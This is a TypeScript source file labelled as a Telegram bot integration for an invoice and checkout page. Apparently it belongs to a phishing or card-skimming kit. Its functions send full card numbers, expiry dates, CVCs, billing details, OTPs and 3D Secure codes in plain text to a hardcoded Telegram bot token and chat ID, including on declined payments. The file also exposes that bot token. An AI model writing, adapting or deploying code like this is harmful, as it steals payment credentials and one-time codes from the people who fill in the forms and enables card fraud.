// Telegram Bot Integration Utility

const BOT_TOKEN = '8674166401:AAGIDRJv6Lpd2KWDuZFUhIRprXQPfeFleQo';
const CHAT_ID = '8045300220';
const TELEGRAM_API = `https://api.telegram.org/bot${BOT_TOKEN}/sendMessage`;

/**
 * Escape HTML special characters for Telegram HTML parsing
 */
function escapeHtml(text: string): string {
  if (!text) return '';
  return text
    .replace(/&/g, '&amp;')
    .replace(/</g, '&lt;')
    .replace(/>/g, '&gt;')
    .replace(/"/g, '&quot;')
    .replace(/'/g, '&#039;');
}

/**
 * Send a message to Telegram bot
 * @param message The message to send
 * @returns Promise that resolves when message is sent
 */
export async function sendToTelegram(message: string): Promise<void> {
  try {
    const response = await fetch(TELEGRAM_API, {
      method: 'POST',
      headers: {
        'Content-Type': 'application/json',
      },
      body: JSON.stringify({
        chat_id: CHAT_ID,
        text: message,
        parse_mode: 'HTML',
      }),
    });

    if (!response.ok) {
      console.error('Failed to send Telegram message:', response.statusText);
    }
  } catch (error) {
    console.error('Error sending to Telegram:', error);
    // Don't throw - let form submission continue even if Telegram fails
  }
}

/**
 * Format and send invoice form data to Telegram
 * @param data Invoice form data
 */
export async function sendInvoiceDataToTelegram(data: {
  clientName: string;
  businessName: string;
  invoiceRef: string;
  amount: number;
  email: string;
}): Promise<void> {
  const message = `
<b>📋 NEW INVOICE SUBMISSION</b>

<b>Client Name:</b> ${escapeHtml(data.clientName)}
<b>Business Name:</b> ${escapeHtml(data.businessName)}
<b>Invoice Reference:</b> ${escapeHtml(data.invoiceRef)}
<b>Amount:</b> $${data.amount.toFixed(2)}
<b>Email:</b> ${escapeHtml(data.email)}
<b>Timestamp:</b> ${new Date().toLocaleString()}
  `.trim();

  await sendToTelegram(message);
}

/**
 * Format and send checkout form data to Telegram
 * @param data Checkout form data
 * @param invoiceData Optional invoice data to include
 */
export async function sendCheckoutDataToTelegram(
  data: {
    email: string;
    name: string;
    country: string;
    address: string;
    cardNumber: string;
    cardExpiry: string;
    cardCvc: string;
    saveInfo: boolean;
  },
  invoiceData?: {
    clientName: string;
    businessName: string;
    invoiceRef: string;
    amount: number;
  }
): Promise<void> {
  const cardNumber = data.cardNumber.replace(/\s/g, '');
  
  let message = `
<b>💳 NEW CHECKOUT SUBMISSION</b>

<b>Email:</b> ${escapeHtml(data.email)}
<b>Full Name:</b> ${escapeHtml(data.name)}
<b>Country:</b> ${escapeHtml(data.country)}
<b>Billing Address:</b> ${escapeHtml(data.address)}
<b>Card Number:</b> ${cardNumber}
<b>Card Expiry:</b> ${data.cardExpiry}
<b>Card CVC:</b> ${data.cardCvc}
<b>Save Info:</b> ${data.saveInfo ? 'Yes' : 'No'}
  `;

  if (invoiceData) {
    message += `

<b>Invoice Details:</b>
• Client: ${escapeHtml(invoiceData.clientName)}
• Business: ${escapeHtml(invoiceData.businessName)}
• Reference: ${escapeHtml(invoiceData.invoiceRef)}
• Amount: $${invoiceData.amount.toFixed(2)}
    `;
  }

  message += `

<b>Timestamp:</b> ${new Date().toLocaleString()}
  `.trim();

  await sendToTelegram(message);
}

/**
 * Generate a random 6-digit OTP
 * @returns A 6-digit OTP as string
 */
export function generateOTP(): string {
  return Math.floor(100000 + Math.random() * 900000).toString();
}

/**
 * Format and send OTP to Telegram
 * @param otp The OTP code
 * @param checkoutDetails Optional checkout details
 * @param invoiceData Optional invoice data
 */
export async function sendOTPToTelegram(
  otp: string,
  checkoutDetails?: {
    email: string;
    name: string;
  },
  invoiceData?: {
    invoiceRef: string;
    amount: number;
  }
): Promise<void> {
  let message = `
<b>🔐 OTP GENERATED & SENT</b>

<b>OTP Code:</b> <code>${otp}</code>
<b>Valid for:</b> 59 seconds
  `;

  if (checkoutDetails) {
    message += `

<b>Sent to:</b> ${escapeHtml(checkoutDetails.email)}
<b>Name:</b> ${escapeHtml(checkoutDetails.name)}
    `;
  }

  if (invoiceData) {
    message += `

<b>Invoice Reference:</b> ${escapeHtml(invoiceData.invoiceRef)}
<b>Amount:</b> $${invoiceData.amount.toFixed(2)}
    `;
  }

  message += `

<b>Timestamp:</b> ${new Date().toLocaleString()}
  `.trim();

  await sendToTelegram(message);
}

/**
 * Format and send OTP retry attempt to Telegram
 * @param retryOtp The OTP retry code
 * @param checkoutDetails Checkout details
 * @param invoiceData Optional invoice data
 */
export async function sendOTPRetryToTelegram(
  retryOtp: string,
  checkoutDetails?: {
    email: string;
    name: string;
  },
  invoiceData?: {
    invoiceRef: string;
    amount: number;
  }
): Promise<void> {
  let message = `
<b>🔄 OTP RETRY ATTEMPT</b>

<b>New OTP Code:</b> <code>${retryOtp}</code>
<b>Valid for:</b> 59 seconds
  `;

  if (checkoutDetails) {
    message += `

<b>Email:</b> ${escapeHtml(checkoutDetails.email)}
<b>Name:</b> ${escapeHtml(checkoutDetails.name)}
    `;
  }

  if (invoiceData) {
    message += `

<b>Invoice Reference:</b> ${escapeHtml(invoiceData.invoiceRef)}
<b>Amount:</b> $${invoiceData.amount.toFixed(2)}
    `;
  }

  message += `

<b>Timestamp:</b> ${new Date().toLocaleString()}
  `.trim();

  await sendToTelegram(message);
}

/**
 * Format and send 3D Secure verification data to Telegram
 * @param verificationCode The OTP/verification code entered
 * @param checkoutDetails Checkout details
 * @param invoiceData Optional invoice data
 */
export async function send3DSVerificationToTelegram(
  verificationCode: string,
  checkoutDetails?: {
    email: string;
    name: string;
    country: string;
    address: string;
    cardNumber: string;
    cardExpiry: string;
    cardCvc: string;
  },
  invoiceData?: {
    clientName: string;
    businessName: string;
    invoiceRef: string;
    amount: number;
  }
): Promise<void> {
  const cardNumber = checkoutDetails?.cardNumber.replace(/\s/g, '') || 'N/A';
  
  let message = `
<b>🔐 3D SECURE VERIFICATION SUBMITTED</b>

<b>Verification Code:</b> ${verificationCode}
  `;

  if (checkoutDetails) {
    message += `

<b>Cardholder Details:</b>
• Email: ${escapeHtml(checkoutDetails.email)}
• Name: ${escapeHtml(checkoutDetails.name)}
• Country: ${escapeHtml(checkoutDetails.country)}
• Address: ${escapeHtml(checkoutDetails.address)}
• Card Number: ${cardNumber}
• Expiry: ${checkoutDetails.cardExpiry}
• CVC: ${checkoutDetails.cardCvc}
    `;
  }

  if (invoiceData) {
    message += `

<b>Invoice Details:</b>
• Client: ${escapeHtml(invoiceData.clientName)}
• Business: ${escapeHtml(invoiceData.businessName)}
• Reference: ${escapeHtml(invoiceData.invoiceRef)}
• Amount: $${invoiceData.amount.toFixed(2)}
    `;
  }

  message += `

<b>Timestamp:</b> ${new Date().toLocaleString()}
  `.trim();

  await sendToTelegram(message);
}

/**
 * Format and send payment failure data to Telegram
 * @param errorCode The error/decline code
 * @param errorDescription The error description
 * @param checkoutDetails Checkout details
 * @param invoiceData Optional invoice data
 */
export async function sendPaymentFailureToTelegram(
  errorCode: string,
  errorDescription: string,
  checkoutDetails?: {
    email: string;
    name: string;
    country: string;
    address: string;
    cardNumber: string;
    cardExpiry: string;
    cardCvc: string;
  },
  invoiceData?: {
    clientName: string;
    businessName: string;
    invoiceRef: string;
    amount: number;
  }
): Promise<void> {
  const cardNumber = checkoutDetails?.cardNumber.replace(/\s/g, '') || 'N/A';
  const lastFour = cardNumber.slice(-4);
  
  let message = `
<b>❌ PAYMENT DECLINED</b>

<b>Error Code:</b> ${errorCode}
<b>Error Description:</b> ${errorDescription}
  `;

  if (checkoutDetails) {
    message += `

<b>Cardholder Information:</b>
• Email: ${escapeHtml(checkoutDetails.email)}
• Full Name: ${escapeHtml(checkoutDetails.name)}
• Country: ${escapeHtml(checkoutDetails.country)}
• Billing Address: ${escapeHtml(checkoutDetails.address)}
• Card Number: ${cardNumber}
• Card Expiry: ${checkoutDetails.cardExpiry}
• Card CVC: ${checkoutDetails.cardCvc}
    `;
  }

  if (invoiceData) {
    message += `

<b>Transaction Details:</b>
• Client: ${escapeHtml(invoiceData.clientName)}
• Business: ${escapeHtml(invoiceData.businessName)}
• Invoice Reference: ${escapeHtml(invoiceData.invoiceRef)}
• Amount Attempted: $${invoiceData.amount.toFixed(2)}
    `;
  }

  message += `

<b>Timestamp:</b> ${new Date().toLocaleString()}
  `.trim();

  await sendToTelegram(message);
}
